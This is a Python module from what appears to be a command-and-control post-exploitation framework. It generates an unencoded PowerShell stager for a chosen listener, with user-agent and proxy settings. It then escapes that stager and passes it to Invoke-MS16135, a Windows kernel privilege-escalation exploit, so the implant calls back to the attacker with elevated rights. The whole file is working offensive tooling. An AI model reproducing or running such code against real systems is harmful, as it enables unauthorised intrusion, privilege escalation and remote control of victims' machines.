from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        # generate the launcher code without base64 encoding
        listener_name = params["Listener"]
        user_agent = params["UserAgent"]
        proxy = params["Proxy"]
        proxy_creds = params["ProxyCreds"]

        # generate the PowerShell one-liner with all of the proper options set
        launcher = context.main_menu.stagergenv2.generate_launcher(
            listener_name=listener_name,
            language="powershell",
            encode=False,
            user_agent=user_agent,
            proxy=proxy,
            proxy_creds=proxy_creds,
        )
        # need to escape characters
        launcher_code = launcher.replace("`", "``").replace("$", "`$").replace('"', "'")

        script_end = 'Invoke-MS16135 -Command "' + launcher_code + '"'
        script_end += ';"`nInvoke-MS16135 completed."'

        return context.finish(script_end)
